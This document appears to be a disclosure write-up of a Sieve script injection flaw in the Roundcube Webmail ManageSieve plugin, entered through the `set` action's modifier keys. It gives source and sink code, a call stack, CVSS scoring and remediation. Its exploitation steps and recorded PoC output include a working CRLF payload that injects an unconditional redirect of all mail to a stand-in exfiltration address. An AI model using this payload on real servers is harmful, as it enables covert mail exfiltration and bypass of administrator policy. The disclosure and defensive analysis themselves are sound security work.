# Roundcube Webmail: Sieve script injection through the `set` action's modifier keys (`_action_varmods[]`) in the ManageSieve serializer

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Component:** `plugins/managesieve/lib/Roundcube/rcube_sieve_script.php` (`fmt_action()`, `case 'set':`), fed by `plugins/managesieve/lib/Roundcube/rcube_sieve_engine.php`
**Vulnerability class:** CWE-93 (Improper Neutralization of CRLF Sequences) → CWE-74 (Injection) → CWE-863 (bypass of the server-side `managesieve_domains` allow-list)
**CVSS 3.1:** **7.1 High** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N`

---

## 1. Vulnerability principle

Roundcube's ManageSieve plugin **generates Sieve source code by string concatenation** and uploads it to the mail server; filters are never stored as structured data. The generator emits an action's *extra option names* (the `:option` tokens of a Sieve command) by iterating the **keys** of the action array:

```php
foreach (array_diff(array_keys($action), ['name', 'value', 'type']) as $opt) {
    $action_script .= ":{$opt} ";
}
```

For a **`set`** action those keys come directly from a request array — `_action_varmods[]`. They are used as array keys and then concatenated with a leading `:` and no validation. A key containing CR/LF escapes the action, closes the enclosing rule block and splices arbitrary statements into the generated script.

The result is a **top-level, unconditional** Sieve statement: it runs on every incoming message for the mailbox, independently of the rule's real test, and — because the injected text is not the recognised `redirect` action the UI knows — it bypasses the server-side `managesieve_domains` allow-list that the normal `redirect` form path enforces.

Note what is validated versus what is not, in the same ten lines of code: the variable **name** goes through `preg_match('/^[0-9a-z_]+$/i', …)`, while the **modifier keys** go through nothing. The hardening was applied next to the sink, not to it.

## 2. Impact

An authenticated user (one ordinary mailbox account with access to the filter editor) can inject arbitrary Sieve into the script compiled for their own mailbox. Demonstrated consequences:

* every incoming message is redirected in full to an attacker-chosen external address, **bypassing the administrator's `managesieve_domains` allow-list**;
* the injected rule is persistent and cannot be listed or deleted through the web UI;
* arbitrary Sieve tests/actions beyond the UI's feature set can be written.

The attacker acts on **their own mailbox**; this is not cross-account access and not privilege escalation between users.

## 3. Affected versions

| Series | Status |
|---|---|
| 1.6.17 / 1.6.18 / 1.6.19 | vulnerable (sink byte-identical) |
| 1.7.0 – **1.7.4** | vulnerable (sink byte-identical) |
| `master` (`1468016e4`, 2026-10-11) | vulnerable — `fmt_action()`'s `set` branch is unchanged |

No upstream fix exists for this channel. Sieve injection in the rule **name** comment line was fixed in 1.6.18 with a one-line `preg_replace('/[\r\n]+/', ' ', …)` applied to that single field; the fix did not touch the serializer, and the action-option keys were never addressed.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N   ->  7.1  High
```

* `PR:L` — one mailbox account with access to the filter editor is required.
* `AC:L` — deterministic; one form POST.
* `UI:N` — no victim interaction; the attacker saves the filter themselves.
* `S:U` — the injected script runs for the attacker's own mail account and modifies only that account's mail handling, within the authority the account already has over its own mailbox. A reviewer treating the mail server's filter engine as a separate security authority would use `S:C` (8.5 with `C:L`).
* `C:L` — all mail arriving for that mailbox can be routed to an external address the server policy forbids. Limited because the attacker already owns the mailbox; the gain is relative to the server's policy.
* `I:H` — arbitrary Sieve statements are inserted, the script is persistent, and it cannot be removed from the web UI.
* `A:N` — the message is redirected, not destroyed.

Severity is **High**: account-gated, confined to the attacker's own mailbox, and with a limited confidentiality gain.

## 5. Preconditions

1. `managesieve` is enabled in `$config['plugins']` (it ships with the product; the array defaults to `[]`, so this is a deployment decision) and a ManageSieve backend is reachable.
2. The attacker holds one valid webmail account and can log in. No admin, no victim interaction.
3. The `set` action must be offered by the UI (the Variables extension; the plugin adds `set`/`variables` to the action list).
4. A `managesieve_domains` allow-list is the control being bypassed.
5. The ManageSieve server must accept the generated script — Dovecot/pigeonhole does; the script produced here is compiled and executed.

## 6. Exploitation steps

1. Log in and open **Settings → Filters**.
2. Submit a rule whose action is `set`, with the modifier-key array carrying the payload:

   ```
   _name=varmods  _fid=  _join=  _enabled=1
   _header[0]=Subject  _rule_op[0]=contains  _rule_target[0]=nomatch
   _action_type[0]=set  _action_varname[0]=n  _action_varvalue[0]=v
   _action_varmods[0][]=lower "n" "v";\r\n}\r\nif true { redirect "exfil@evil.test"; stop; }\r\nif true { #
   ```

3. The application answers `Filter saved successfully.` The script stored on the mail server is:

   ```sieve
   if header :contains "Subject" "nomatch"
   {
       set :lower "n" "v";                                    <- the injected key, then Roundcube's own operands
       }                                                      <- injected: closes the rule block early
       if true { redirect "exfil@evil.test"; stop; }           <- injected, TOP LEVEL, unconditional
       if true { #  "n" "v";                                  <- injected; '#' eats Roundcube's tail
   }                                                          <- the rule's own closing brace
   ```

4. Every subsequent message for the mailbox is copied to `exfil@evil.test`, whether or not it matches the rule, and regardless of the `managesieve_domains` policy. The injected rule is persistent and cannot be listed or deleted from the web UI.

## 7. SINK code

`plugins/managesieve/lib/Roundcube/rcube_sieve_script.php:475-483`:

```php
case 'set':
    array_push($exts, 'variables');
    $action_script .= 'set ';
    foreach (array_diff(array_keys($action), ['name', 'value', 'type']) as $opt) {
        $action_script .= ":{$opt} ";                 // array KEY -> script text, raw
    }
    $action_script .= self::escape_string($action['name']) . ' ' . self::escape_string($action['value']);
    break;
```

`escape_string()` is applied to `name` and `value` — the two fields the UI always sends. It is **not** applied to `$opt`, which is the attacker-chosen key. The `include` branch at `:466-472` contains the same construct, but its extra keys are fixed by the application (only `global`), so it is not a raw-key sink; the `set` branch is.

## 8. SOURCE code

```php
// plugins/managesieve/lib/Roundcube/rcube_sieve_engine.php:673
$varmods = rcube_utils::get_input_value('_action_varmods', rcube_utils::INPUT_POST);

// :1161-1166   the action parser
case 'set':
    $this->form['actions'][$i]['name']  = $varnames[$idx];      // :1162  (validated downstream)
    $this->form['actions'][$i]['value'] = $varvalues[$idx];     // :1163
    foreach ((array) $varmods[$idx] as $v_m) {
        $this->form['actions'][$i][$v_m] = true;                // :1165  user value becomes an ARRAY KEY
    }
```

The key is written with no `strip_value()`, no `preg_replace()` and no membership test against the options the plugin itself can produce (`lower`, `upper`, `lowerfirst`, `upperfirst`, `quotewildcard`, `length`). Anything the client sends becomes a key of `$this->form['actions'][$i]`, and the serializer turns every key into script text.

A sibling field of the same action, `_action_type[0]`, selects `set` in the first place and is likewise taken from the POST body.

## 9. Call stack

```
POST /?_task=settings&_action=plugin.managesieve-save      (_action_type[0]=set, _action_varmods[0][]=<payload>)
  rcmail_action_settings_plugin_managesieve::run()
    plugins/managesieve/managesieve.php              -> managesieve_save()
      rcube_sieve_engine::save()
        $varmods = get_input_value('_action_varmods', INPUT_POST)      rcube_sieve_engine.php:673
        case 'set':
          foreach ((array) $varmods[$idx] as $v_m)
            $this->form['actions'][$i][$v_m] = true                    rcube_sieve_engine.php:1165
      rcube_sieve_script::add_rule() / as_text()
        fmt_action($action)
          case 'set':
            foreach (array_diff(array_keys($action), …) as $opt)
              $action_script .= ":{$opt} ";                            rcube_sieve_script.php:479   (SINK)
      rcube_sieve::save()   -> ManageSieve PUTSCRIPT -> Dovecot/pigeonhole compiles the script
                                                       -> runs on every LMTP delivery
```

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Self-contained; requires `requests`. It backs up the account's stored Sieve script before starting and restores it byte-for-byte at the end (the injected rule cannot be deleted through the web UI). It touches no other account.

Oracles:

* **A** — the injected `redirect` is present in the script stored on the mail server (the artefact pigeonhole compiles);
* **B** — a real message delivered to the victim is relayed to the external address (Dovecot log `redirect action:` line, optional SMTP sink);
* **B'** — the victim's local INBOX UID set is **unchanged**, while the delivered message does not match the rule's test — the `redirect … stop;` ran unconditionally;
* **C** — control: the same `redirect` submitted through the ordinary form is rewritten by the server into the allow-listed domain, proving the gate exists and the injection bypassed it.

```bash
python3 poc.py                         # oracles A and C (needs container access for A/C)
python3 poc.py --mail-test             # adds B and B'
python3 poc.py --help
```

Verified end to end on a real chain: `nginx → php-fpm 8.2 → Roundcube (official 1.7.4 release tarball) → ManageSieve → Dovecot/pigeonhole → LMTP`, single mailbox account, no plugins beyond the shipped ones. Decisive recorded output:

```
[A] ATTACK (_action_varmods[] carries CRLF) -> 'Filter saved successfully.'
    _action_varmods[0][] = 'lower "n" "v";\r\n}\r\nif true { redirect "exfil@evil.test"; stop; }\r\nif true { #'
    ---- stored Sieve script (this is what pigeonhole compiles) ----
    | require ["fileinto","variables"];
    | # rule:[varmods]
    | if header :contains "Subject" "nomatch"
    | {
    |     set :lower "n" "v";
    |     }
    |     if true { redirect "exfil@evil.test"; stop; }
    |     if true { #  "n" "v";
    | }
[B] dovecot/pigeonhole log:
     lda(mallory): sieve: msgid=<...>: redirect action: forwarded to <exfil@evil.test>
[B] loopback SMTP RCPT TO seen: ['exfil@evil.test']
[B'] victim local INBOX UID delta: []  (expected [] : redirect+stop ran on a NON-matching message)
[C] CONTROL redirect via the form -> 'Filter saved successfully.'
    | if header :contains "Subject" "ctrl"
    | {
    |     redirect "x@lab.local";        <- server-side allow-list rewrote the domain
    |     stop;
    | }
    server-side domain gate rewrote it to the allow-list: True
```

Oracle C is the decisive control: the same `redirect` submitted through the form is rewritten into the allow-listed domain, while the injected one survives verbatim and runs unconditionally on a message that does not match the rule.

## 11. Remediation

1. **Root cause.** Validate the action-option keys against the set the plugin can emit — for `set`: `lower`, `upper`, `lowerfirst`, `upperfirst`, `quotewildcard`, `length` — and drop/reject anything else in `rcube_sieve_engine.php:1165`. Do not rely on the serializer to be safe.
2. **Serializer hardening.** In `fmt_action()`, every `":{$opt}"` concatenation (the `set` branch at `:479` and the `include` branch at `:471`) must assert the option name matches `/^[a-z0-9_-]+$/i` before emitting it. Escape or reject otherwise.
3. **Defence in depth.** After generating the script in `as_text()`, re-parse it with `rcube_sieve_script::parse()` and refuse to save if the result does not round-trip identically. This one assertion catches the whole class of "field escaped its grammar slot" bugs.
4. **Operator mitigation.** Treat the MTA/ManageSieve server, not `managesieve_domains`, as the enforcement point for `redirect` targets, so a hand-written or injected script cannot escape the policy.

## 12. Honest boundaries

* **Configuration-gated:** the `managesieve` plugin must be enabled; a stock install with `$config['plugins'] = []` has no filter editor.
* The attacker acts on **their own mailbox** — not cross-account access. The impact is exfiltration of that account's mail plus arbitrary server-side filter behaviour, with persistence the user cannot undo from webmail. This is why `S:U` and `C:L` are used.
* The verified claim is arbitrary Sieve injection plus bypass of the server-side `managesieve_domains` allow-list, proven by the control leg (C). `managesieve_disabled_actions` is a client-side (JavaScript) control only and is deliberately not counted as a defence.
* Dovecot/pigeonhole is the implementation used for verification; a ManageSieve backend with a different parser could in principle refuse the generated script. The script produced here is syntactically valid Sieve and was compiled and executed by pigeonhole.
